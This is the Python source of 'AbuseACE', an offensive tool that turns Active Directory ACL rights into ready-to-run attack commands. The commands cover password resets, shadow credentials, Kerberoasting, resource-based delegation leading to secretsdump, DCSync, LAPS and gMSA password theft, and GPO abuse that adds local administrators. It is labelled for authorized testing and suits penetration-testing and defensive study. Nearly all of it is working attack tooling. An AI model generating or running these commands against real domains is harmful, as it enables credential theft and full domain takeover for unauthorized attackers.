#!/usr/bin/env python3
"""AbuseACE - generate ready-to-run AD ACL abuse commands for a given ACE/edge.

Model: abuses are the primary unit; rights point at abuses (many-to-many).
The full-control cluster (GenericAll/WriteDacl/WriteOwner/Owns) resolves to an
escalation prefix + a target-type abuse menu. Credentials are rendered per-tool
so password / NT hash / Kerberos are handled in one place.

For authorized testing only.
"""

import argparse
import re
import sys

# ---------------------------------------------------------------------------
# colors
# ---------------------------------------------------------------------------
CYAN = "\033[36m"
BOLD = "\033[1m"
YELLOW = "\033[33m"
DIM = "\033[2m"
RESET = "\033[0m"


def c_(text, code, enabled):
    return f"{code}{text}{RESET}" if enabled else text


# ---------------------------------------------------------------------------
# edge letters
# ---------------------------------------------------------------------------
LETTER = {
    "u": "user", "g": "group", "c": "computer",
    "d": "domain", "o": "ou", "p": "gpo", "t": "template", "m": "gmsa",
}

# right aliases -> canonical
RIGHT_ALIASES = {
    "genericall": "GenericAll", "ga": "GenericAll", "fullcontrol": "GenericAll",
    "genericwrite": "GenericWrite", "gw": "GenericWrite",
    "writeproperty": "GenericWrite", "writeproperties": "GenericWrite",
    "writedacl": "WriteDacl", "writedac": "WriteDacl",
    "writeowner": "WriteOwner", "wo": "WriteOwner",
    "owns": "Owns", "owner": "Owns", "ownership": "Owns",
    "addself": "AddSelf", "self": "AddSelf", "selfmembership": "AddSelf", "selfmembers": "AddSelf",
    "addmember": "AddMember", "addmembers": "AddMember", "writemembers": "AddMember",
    "forcechangepassword": "ForceChangePassword", "resetpassword": "ForceChangePassword",
    "user-force-change-password": "ForceChangePassword",
    "writespn": "WriteSPN", "serviceprincipalname": "WriteSPN",
    "addkeycredentiallink": "AddKeyCredentialLink", "shadowcredentials": "AddKeyCredentialLink",
    "shadowcred": "AddKeyCredentialLink", "shadowcreds": "AddKeyCredentialLink",
    "keycredential": "AddKeyCredentialLink", "msds-keycredentiallink": "AddKeyCredentialLink",
    "readlapspassword": "ReadLAPSPassword", "readlaps": "ReadLAPSPassword", "laps": "ReadLAPSPassword",
    "readgmsapassword": "ReadGMSAPassword", "readgmsa": "ReadGMSAPassword", "gmsa": "ReadGMSAPassword",
    "allextendedrights": "AllExtendedRights", "aer": "AllExtendedRights", "extendedrights": "AllExtendedRights",
    "dcsync": "DCSync", "ds-replication-get-changes-all": "DCSync", "getchangesall": "DCSync",
    "getchanges": "DCSync", "ds-replication-get-changes": "DCSync",
    "addallowedtoact": "AddAllowedToAct", "allowedtoact": "AddAllowedToAct", "rbcd": "AddAllowedToAct",
    "writeaccountrestrictions": "AddAllowedToAct",
    "msds-allowedtoactonbehalfofotheridentity": "AddAllowedToAct",
}

FULL_CONTROL = {"GenericAll", "WriteDacl", "WriteOwner", "Owns"}


# ---------------------------------------------------------------------------
# credential context + per-tool auth rendering
# ---------------------------------------------------------------------------
class Ctx:
    def __init__(self, args):
        principal, secret = self._split_cred(args.controller)
        self.from_type = args.from_type
        self.to_type = args.to_type

        # computer controllers carry a trailing $
        if self.from_type == "computer" and not principal.endswith("$"):
            principal += "$"
        self.controller = principal

        self.kerberos = args.kerberos
        self.secret = secret or ""
        self.is_hash = args.hash or self._looks_like_hash(self.secret)
        # normalize hash forms
        self.nt = ""
        self.lmnt = ""
        if self.is_hash and self.secret:
            if ":" in self.secret:
                lm, nt = self.secret.split(":", 1)
            else:
                lm, nt = "aad3b435b51404eeaad3b435b51404ee", self.secret
            self.nt = nt
            self.lmnt = f"{lm}:{nt}"

        self.beneficiary = args.member or self.controller
        self.domain = args.domain or "<domain>"
        self.dc_ip = args.dc or "<DC_IP>"
        self.dc_host = args.dc_host or "<DC_HOST_FQDN>"
        self.target = args.target or "<target>"

        self.new_pass = args.new_pass
        self.fake_computer = args.fake_computer
        self.fake_pass = args.fake_pass
        self.spn = args.spn

    @staticmethod
    def _split_cred(raw):
        if raw is None:
            return "<controlled_user>", ""
        if ":" in raw:
            p, s = raw.split(":", 1)
            return p, s
        return raw, ""

    @staticmethod
    def _looks_like_hash(secret):
        return bool(re.fullmatch(r"[0-9a-fA-F]{32}(:[0-9a-fA-F]{32})?", secret or ""))

    # helpers
    @property
    def target_bare(self):
        return self.target[:-1] if self.target.endswith("$") else self.target

    @property
    def target_fqdn(self):
        return f"{self.target_bare}.{self.domain}"

    @property
    def domain_dn(self):
        if self.domain.startswith("<"):
            return "<domain_DN>"
        return ",".join(f"DC={p}" for p in self.domain.split("."))


# --- auth renderers -------------------------------------------------------
def bad_base(c):
    if c.kerberos:
        auth = "-k"
    elif c.is_hash:
        auth = f"-p ':{c.nt}'"
    else:
        auth = f"-p '{c.secret or '<pass>'}'"
    return f"bloodyAD --host {c.dc_ip} -d {c.domain} -u {c.controller} {auth}"


def imp_flags(c):
    if c.kerberos:
        return "-k -no-pass "
    if c.is_hash:
        return f"-hashes :{c.nt} "
    return ""


def imp_princ(c):
    if c.kerberos or c.is_hash:
        return f"'{c.domain}/{c.controller}'"
    return f"'{c.domain}/{c.controller}:{c.secret or '<pass>'}'"


def net_cmd(c, action):
    """Return a `net rpc` command string, or None if unsupported (Kerberos)."""
    if c.kerberos:
        return None
    if c.is_hash:
        return (f"net rpc {action} -U \"{c.domain}/{c.controller}%{c.nt}\" "
                f"--pw-nt-hash -S {c.dc_ip}")
    return (f"net rpc {action} -U \"{c.domain}/{c.controller}%{c.secret or '<pass>'}\" "
            f"-S {c.dc_ip}")


def ldap_conn(c):
    if c.kerberos:
        return f"ldap_shell {c.domain}/{c.controller} -k -no-pass -dc-ip {c.dc_ip}"
    if c.is_hash:
        return f"ldap_shell {c.domain}/{c.controller} -hashes :{c.nt} -dc-ip {c.dc_ip}"
    return f"ldap_shell {c.domain}/{c.controller}:{c.secret or '<pass>'} -dc-ip {c.dc_ip}"


def certipy_auth(c):
    if c.kerberos:
        return f"-u {c.controller}@{c.domain} -k -no-pass"
    if c.is_hash:
        return f"-u {c.controller}@{c.domain} -hashes :{c.nt}"
    return f"-u {c.controller}@{c.domain} -p '{c.secret or '<pass>'}'"


def nxc_auth(c):
    if c.is_hash:
        return f"-u '{c.controller}' -H {c.nt}"
    return f"-u '{c.controller}' -p '{c.secret or '<pass>'}'"


def pyw_auth(c):
    if c.kerberos:
        return f"-u '{c.controller}' -k"
    if c.is_hash:
        return f"-u '{c.controller}' -H {c.lmnt}"
    return f"-u '{c.controller}' -p '{c.secret or '<pass>'}'"


# ---------------------------------------------------------------------------
# action builders  ->  dict(desc, variants=[(label,[cmds])], check, note)
# ---------------------------------------------------------------------------
def A(desc, variants, check=None, note=None):
    return {"desc": desc, "variants": variants, "check": check, "note": note}


def act_set_owner(c):
    return A("Make controlled account owner of the target", [
        ("bloodyAD", [f"{bad_base(c)} set owner '{c.target}' '{c.beneficiary}'"]),
        ("Impacket", [f"owneredit.py -action write -new-owner '{c.beneficiary}' "
                      f"-target '{c.target}' {imp_flags(c)}-dc-ip {c.dc_ip} {imp_princ(c)}"]),
    ])


def act_grant_full(c):
    return A("Grant FullControl (GenericAll) over the target", [
        ("bloodyAD", [f"{bad_base(c)} add genericAll '{c.target}' '{c.beneficiary}'"]),
        ("Impacket", [f"dacledit.py -action write -rights FullControl -principal '{c.beneficiary}' "
                      f"-target '{c.target}' {imp_flags(c)}-dc-ip {c.dc_ip} {imp_princ(c)}"]),
    ], note="Lighter alternative: grant only WriteMembers (groups) / the specific "
            "WriteProperty you need instead of FullControl.")


def act_add_member(c):
    variants = [("bloodyAD", [f"{bad_base(c)} add groupMember '{c.target}' '{c.beneficiary}'"])]
    net = net_cmd(c, f'group addmem "{c.target}" "{c.beneficiary}"')
    if net:
        variants.append(("net", [net]))
    variants.append(("ldap_shell", [
        ldap_conn(c),
        "# then, inside the shell:",
        f"add_user_to_group {c.beneficiary} {c.target}",
        f"get_group_users {c.target}        # verify from the same shell",
    ]))
    check_net = net_cmd(c, f'group members "{c.target}"')
    check = ("net", [check_net]) if check_net else None
    return A("Add controlled account (beneficiary) to the target group", variants, check=check)


def act_force_change_password(c):
    variants = [("bloodyAD", [f"{bad_base(c)} set password '{c.target}' '{c.new_pass}'"])]
    net = net_cmd(c, f'password "{c.target}" "{c.new_pass}"')
    if net:
        variants.append(("net", [net]))
    return A("Reset the target user's password (no knowledge of old password)", variants,
             note="Reset-Password is an extended right: needs GenericAll / "
                  "AllExtendedRights / ForceChangePassword — NOT GenericWrite.")


def act_shadow_creds(c):
    return A("Shadow Credentials: write msDS-KeyCredentialLink -> PKINIT -> NT hash", [
        ("certipy", [f"certipy shadow auto {certipy_auth(c)} -account '{c.target}' "
                     f"-dc-ip {c.dc_ip} -dc-host {c.dc_host} -target-ip {c.dc_ip}"]),
        ("bloodyAD", [f"{bad_base(c)} add shadowCredentials '{c.target}'"]),
        ("pywhisker", [
            f"python3 pywhisker.py -d '{c.domain}' {pyw_auth(c)} --target '{c.target}' --action add -v",
            "# then authenticate with the produced pfx:",
            f"certipy auth -domain {c.domain} -username '{c.target}' -pfx <cert.pfx> -dc-ip {c.dc_ip}",
        ]),
    ], note="Works on user AND computer objects. Needs GenericAll / GenericWrite / "
            "WriteProperty:msDS-KeyCredentialLink.")


def act_targeted_kerberoast(c):
    return A("Targeted Kerberoast: write a fake SPN, request, crack offline", [
        ("targetedKerberoast", [
            f"./targetedKerberoast.py -v -d '{c.domain}' {pyw_auth(c)} -f hashcat "
            f"--dc-ip {c.dc_ip} --request-user '{c.target}' --dc-host {c.dc_host}"]),
        ("manual", [
            f"{bad_base(c)} set object '{c.target}' servicePrincipalName -v '{c.spn}'",
            f"GetUserSPNs.py -request-user '{c.target}' -dc-ip {c.dc_ip} {imp_flags(c)}{imp_princ(c)}",
            f"{bad_base(c)} set object '{c.target}' servicePrincipalName -v ''   # cleanup",
        ]),
    ])


def act_asreproast(c):
    return A("ASREPRoast: set DONT_REQ_PREAUTH on the target, request AS-REP, crack", [
        ("bloodyAD + Impacket", [
            f"{bad_base(c)} add uac '{c.target}' -f DONT_REQ_PREAUTH",
            f"GetNPUsers.py '{c.domain}/{c.target}' -no-pass -dc-ip {c.dc_ip} -format hashcat",
            f"{bad_base(c)} remove uac '{c.target}' -f DONT_REQ_PREAUTH   # cleanup",
        ]),
    ], note="Same right class as targeted kerberoast (GenericWrite on userAccountControl).")


def act_logon_script(c):
    return A("Set a logon script (GenericWrite on scriptPath)", [
        ("bloodyAD", [f"{bad_base(c)} set object '{c.target}' scriptPath -v 'evil.bat'"]),
    ], note="Payload must be reachable via NETLOGON; fires at the target's next logon.")


def act_rbcd(c):
    cmds = ["# Check machine account quota first:  nxc ldap <DC> ... -M maq"]
    if c.from_type == "computer":
        source = c.controller                      # you already control a computer
    else:
        source = c.fake_computer                   # create one (needs MAQ > 0)
        cmds.append(
            f"addcomputer.py -computer-name '{c.fake_computer}' -computer-pass '{c.fake_pass}' "
            f"-dc-ip {c.dc_ip} {imp_flags(c)}'{c.domain}/{c.controller}'"
            if (c.is_hash or c.kerberos) else
            f"addcomputer.py -computer-name '{c.fake_computer}' -computer-pass '{c.fake_pass}' "
            f"-dc-ip {c.dc_ip} '{c.domain}/{c.controller}:{c.secret or '<pass>'}'")
    # write the delegation attribute, authenticating as the controller
    cmds.append(
        f"rbcd.py -delegate-to '{c.target}' -delegate-from '{source}' -dc-ip {c.dc_ip} "
        f"-action write {imp_flags(c)}'{c.domain}/{c.controller}'" if (c.is_hash or c.kerberos)
        else f"rbcd.py -delegate-to '{c.target}' -delegate-from '{source}' -dc-ip {c.dc_ip} "
             f"-action write '{c.domain}/{c.controller}:{c.secret or '<pass>'}'")
    # request the ticket, authenticating as the delegate-from account
    if source == c.controller:
        g_flags = imp_flags(c)
        g_princ = (f"'{c.domain}/{c.controller}'" if (c.is_hash or c.kerberos)
                   else f"'{c.domain}/{c.controller}:{c.secret or '<pass>'}'")
    else:
        g_flags = ""
        g_princ = f"'{c.domain}/{source}:{c.fake_pass}'"
    cmds += [
        f"getST.py -spn cifs/{c.target_fqdn} -impersonate Administrator -dc-ip {c.dc_ip} "
        f"{g_flags}{g_princ}",
        f"export KRB5CCNAME=Administrator@cifs_{c.target_fqdn}@{c.domain.upper()}.ccache",
        f"secretsdump.py -k -no-pass {c.target_fqdn}",
    ]
    bad = [(f"bloodyAD (write only)",
            [f"{bad_base(c)} add rbcd '{c.target}' '{source}'"])]
    return A("Resource-Based Constrained Delegation -> impersonate on the target computer",
             [("Impacket", cmds)] + bad,
             note=("from=computer: delegates from your controlled machine account. "
                   "from=user: creates a fake computer (requires MachineAccountQuota > 0)."))


def act_dcsync_grant(c):
    return A("Grant DCSync replication rights to the beneficiary, then replicate", [
        ("bloodyAD", [
            f"{bad_base(c)} add dcsync '{c.beneficiary}'",
            f"secretsdump.py -just-dc {imp_flags(c)}-dc-ip {c.dc_ip} {imp_princ(c)}",
        ]),
        ("Impacket", [
            f"dacledit.py -action write -rights DCSync -principal '{c.beneficiary}' "
            f"-target-dn '{c.domain_dn}' {imp_flags(c)}-dc-ip {c.dc_ip} {imp_princ(c)}",
            f"secretsdump.py -just-dc {imp_flags(c)}-dc-ip {c.dc_ip} {imp_princ(c)}",
        ]),
    ], note="Right must be on the DOMAIN object. Grants DS-Replication-Get-Changes[-All].")


def act_dcsync_direct(c):
    return A("Replicate secrets (DCSync rights already held)", [
        ("Impacket", [f"secretsdump.py -just-dc {imp_flags(c)}-dc-ip {c.dc_ip} {imp_princ(c)}"]),
    ])


def act_read_laps(c):
    return A("Read LAPS local-admin password on the target computer", [
        ("nxc", [f"nxc ldap {c.dc_ip} {nxc_auth(c)} -M laps"]),
        ("bloodyAD", [f"{bad_base(c)} get search "
                      f"--filter '(sAMAccountName={c.target})' "
                      f"--attr ms-Mcs-AdmPwd,msLAPS-Password,msLAPS-EncryptedPassword"]),
    ], note="Legacy LAPS = ms-Mcs-AdmPwd; Windows LAPS = msLAPS-Password / "
            "msLAPS-EncryptedPassword (encrypted blob needs a privileged reader).")


def act_read_gmsa(c):
    return A("Read the gMSA managed password (derive NT hash)", [
        ("gMSADumper", [f"python3 gMSADumper.py -u '{c.controller}' "
                        + (f"-p '{c.secret or '<pass>'}'" if not c.is_hash else f"-p '{c.lmnt}'")
                        + f" -d '{c.domain}' -l {c.dc_ip}"]),
        ("nxc", [f"nxc ldap {c.dc_ip} {nxc_auth(c)} --gmsa"]),
        ("bloodyAD", [f"{bad_base(c)} get object '{c.target}' --attr msDS-ManagedPassword"]),
    ])


def act_gpo_abuse(c):
    return A("Abuse a writable GPO (add local admin / scheduled task)", [
        ("pyGPOAbuse", [
            f"python3 pygpoabuse.py {c.domain}/{c.controller}:{c.secret or '<pass>'} "
            f"-gpo-id '<GPO_GUID>' -dc-ip {c.dc_ip} "
            f"-command 'net localgroup administrators {c.controller} /add' -taskname Update -f"]),
    ], note="Pass the target GPO's GUID via -gpo-id (use -t to carry the GPO name/GUID).")


def act_ou_abuse(c):
    return A("Abuse control over an OU", [
        ("Impacket", [
            "# Option 1: push an ACE to all descendant objects (inheritance):",
            f"dacledit.py -action write -rights FullControl -inheritance "
            f"-principal '{c.beneficiary}' -target-dn '<OU_DN>' {imp_flags(c)}-dc-ip {c.dc_ip} {imp_princ(c)}",
            "# Option 2: link a malicious GPO by writing the OU's gPLink attribute.",
        ]),
    ], note="Most impactful via inherited ACEs onto child users/computers.")


# ---------------------------------------------------------------------------
# resolver:  (right, to_type) -> (escalation_prefix, menu, summary)
# ---------------------------------------------------------------------------
def full_menu(to):
    return {
        "user": [act_force_change_password, act_shadow_creds, act_targeted_kerberoast, act_asreproast],
        "group": [act_add_member],
        "computer": [act_rbcd, act_shadow_creds, act_read_laps],
        "domain": [act_dcsync_grant],
        "gpo": [act_gpo_abuse],
        "ou": [act_ou_abuse],
        "gmsa": [act_read_gmsa],
    }.get(to, [])


def write_menu(to):
    return {
        "user": [act_shadow_creds, act_targeted_kerberoast, act_asreproast, act_logon_script],
        "group": [act_add_member],
        "computer": [act_rbcd, act_shadow_creds],
        "gpo": [act_gpo_abuse],
    }.get(to, [])


def aer_menu(to):
    return {
        "user": [act_force_change_password],
        "computer": [act_read_laps],
        "domain": [act_dcsync_grant],
        "gmsa": [act_read_gmsa],
    }.get(to, [])


def resolve(right, to):
    """Return (escalation actions, menu actions, summary string)."""
    esc = []
    if right in FULL_CONTROL:
        if right == "WriteOwner":
            esc = [act_set_owner, act_grant_full]
        elif right in ("WriteDacl", "Owns"):
            esc = [act_grant_full]
        # GenericAll -> no escalation
        menu = full_menu(to)
        summary = "Escalate to FullControl, then abuse by target type"
        if right == "GenericAll":
            summary = "FullControl already held; abuse by target type"
        return esc, menu, summary

    if right == "AllExtendedRights":
        return [], aer_menu(to), "Extended-rights abuses for this target type"

    if right in ("GenericWrite",):
        return [], write_menu(to), "Property-write abuses (no DACL/owner, no password reset)"

    if right in ("AddSelf", "AddMember"):
        if to != "group":
            return [], [], None  # self/add-member only make sense against a group
        return [], [act_add_member], "Add member to group"

    single = {
        "ForceChangePassword": act_force_change_password,
        "WriteSPN": act_targeted_kerberoast,
        "AddKeyCredentialLink": act_shadow_creds,
        "AddAllowedToAct": act_rbcd,
        "ReadLAPSPassword": act_read_laps,
        "ReadGMSAPassword": act_read_gmsa,
        "DCSync": act_dcsync_direct,
    }
    if right in single:
        return [], [single[right]], "Direct abuse"
    return [], [], None


# ---------------------------------------------------------------------------
# rendering
# ---------------------------------------------------------------------------
def render(actions, c, use_color, tool_filter):
    n = 0
    for build in actions:
        act = build(c)
        variants = act["variants"]
        if tool_filter:
            variants = [v for v in variants if any(t in v[0].lower() for t in tool_filter)]
            if not variants:
                continue
        n += 1
        print(c_(f"[{n}] {act['desc']}", BOLD, use_color))
        if act.get("note"):
            print(c_(f"    # {act['note']}", DIM, use_color))
        multi = len(variants) > 1
        for i, (label, cmds) in enumerate(variants):
            if multi:
                tag = chr(ord("A") + i)
                print(c_(f"  {tag}. {label}", CYAN, use_color))
                indent = "     "
            else:
                print(c_(f"  via {label}", CYAN, use_color))
                indent = "     "
            for cmd in cmds:
                print(indent + cmd)
        if act.get("check"):
            label, cmds = act["check"]
            print(c_(f"  check ({label})", DIM, use_color))
            for cmd in cmds:
                print("     " + cmd)
        print()


def parse_edge(args):
    """Resolve from_type/to_type from -e/--edge or --from/--to."""
    frm = to = None
    if args.edge:
        e = args.edge.lower().replace("-", "").replace("_", "")
        if "2" in e:
            a, b = e.split("2", 1)
            frm = LETTER.get(a[:1])
            to = LETTER.get(b[:1])
    if args.from_type_opt:
        frm = args.from_type_opt
    if args.to_type_opt:
        to = args.to_type_opt
    return frm, to


# ---------------------------------------------------------------------------
# main
# ---------------------------------------------------------------------------
def main():
    p = argparse.ArgumentParser(
        description="Generate ready-to-run AD ACL abuse commands for an ACE/edge.",
        epilog="Example: AbuseACE.py WriteOwner -e u2g -c 'tyron:Pass123' -t 'IT Staff' "
               "-d sevenkingdoms.local --dc 192.168.56.10")
    p.add_argument("right", nargs="?", help="The ACE / right (GenericAll, WriteOwner, GenericWrite, "
                   "WriteDacl, Owns, Self, AddMember, ForceChangePassword, WriteSPN, "
                   "ShadowCredentials, RBCD, ReadLAPSPassword, ReadGMSAPassword, "
                   "AllExtendedRights, DCSync)")
    p.add_argument("-e", "--edge", help="Edge token <from>2<to>, e.g. u2g (u=user g=group "
                   "c=computer d=domain o=ou p=gpo t=template m=gmsa)")
    p.add_argument("--from", dest="from_type_opt", choices=list(set(LETTER.values())),
                   help="Controller object type (overrides -e)")
    p.add_argument("--to", dest="to_type_opt", choices=list(set(LETTER.values())),
                   help="Target object type (overrides -e)")
    p.add_argument("-c", "--controller", help="Controlled principal 'name:secret'")
    p.add_argument("-H", "--hash", action="store_true", help="Treat the secret as an NT hash")
    p.add_argument("-k", "--kerberos", action="store_true", help="Use Kerberos ccache (KRB5CCNAME)")
    p.add_argument("-t", "--target", help="Target object (sAMAccountName / name)")
    p.add_argument("-m", "--member", help="Beneficiary principal (default: the controller)")
    p.add_argument("-d", "--domain", help="Domain (FQDN)")
    p.add_argument("--dc", help="DC IP")
    p.add_argument("--dc-host", help="DC FQDN (needed for Kerberos/certipy/kerberoast)")
    p.add_argument("--new-pass", default="Newp@ssw0rd!", help="Password to set (reset actions)")
    p.add_argument("--fake-computer", default="ATTACK01$", help="Fake computer for RBCD (from=user)")
    p.add_argument("--fake-pass", default="Fakep@ss123", help="Password for the fake computer")
    p.add_argument("--spn", default="cifs/fake", help="Fake SPN for targeted kerberoast")
    p.add_argument("--tool", action="append", help="Only show these tools (repeatable)")
    p.add_argument("--no-color", action="store_true", help="Disable color (auto-off when piped)")
    p.add_argument("--list", action="store_true", help="List supported rights and exit")
    args = p.parse_args()

    if args.list:
        groups = [
            ("Object control (escalate to FullControl, then abuse by target)",
             ["GenericAll", "GenericWrite", "WriteDacl", "WriteOwner", "Owns"]),
            ("Targeted abuse",
             ["AddSelf", "AddMember", "ForceChangePassword",
              "AddKeyCredentialLink    (Shadow Credentials)",
              "AddAllowedToAct         (RBCD; also WriteAccountRestrictions)",
              "WriteSPN                (Targeted Kerberoast)",
              "AllExtendedRights"]),
            ("Credential read / replication",
             ["ReadLAPSPassword", "ReadGMSAPassword",
              "DCSync                  (GetChanges + GetChangesAll)"]),
        ]
        print("Supported edges - named as BloodHound CE shows them "
              "(case-insensitive, aliases accepted):\n")
        for title, items in groups:
            print(f"  {title}:")
            for it in items:
                print(f"    {it}")
            print()
        print("Edge letters: " + ", ".join(f"{k}={v}" for k, v in LETTER.items()))
        return 0

    if not args.right or not args.controller:
        p.error("right and -c/--controller are required (or use --list)")

    canon = RIGHT_ALIASES.get(args.right.lower())
    if not canon:
        p.error(f"unknown right '{args.right}'. Use --list to see supported rights.")

    frm, to = parse_edge(args)
    # infer target type when unambiguous
    if not to:
        to = {"WriteSPN": "user", "ForceChangePassword": "user", "AddKeyCredentialLink": "user",
              "AddMember": "group", "AddSelf": "group", "AddAllowedToAct": "computer",
              "ReadLAPSPassword": "computer", "ReadGMSAPassword": "gmsa",
              "DCSync": "domain"}.get(canon)
    if not to:
        p.error("could not determine target type; pass -e <from>2<to> or --to <type>")
    if not frm:
        frm = "user"
    args.from_type, args.to_type = frm, to

    c = Ctx(args)
    esc, menu, summary = resolve(canon, to)

    if not (esc or menu):
        print(f"[!] No abuse mapping for {canon} over {to}.", file=sys.stderr)
        print("    (This right may not be abusable against that object type, "
              "or isn't modeled yet.)", file=sys.stderr)
        return 1

    use_color = sys.stdout.isatty() and not args.no_color
    tool_filter = [t.lower() for t in args.tool] if args.tool else None

    hdr = f" {canon}  ({frm} -> {to})"
    print(c_("=" * 64, CYAN, use_color))
    print(c_(hdr, BOLD, use_color))
    print(c_("=" * 64, CYAN, use_color))
    meta = f"controller: {c.controller}   target: {c.target}"
    if c.beneficiary != c.controller:
        meta += f"   beneficiary: {c.beneficiary}"
    print(meta)
    print(c_(f"Abuse path: {summary}", DIM, use_color))
    print()

    if esc:
        print(c_("--- Escalation ---", YELLOW, use_color))
        render(esc, c, use_color, tool_filter)
    if menu:
        print(c_("--- Abuse menu ---", YELLOW, use_color))
        render(menu, c, use_color, tool_filter)
    return 0


if __name__ == "__main__":
    sys.exit(main())
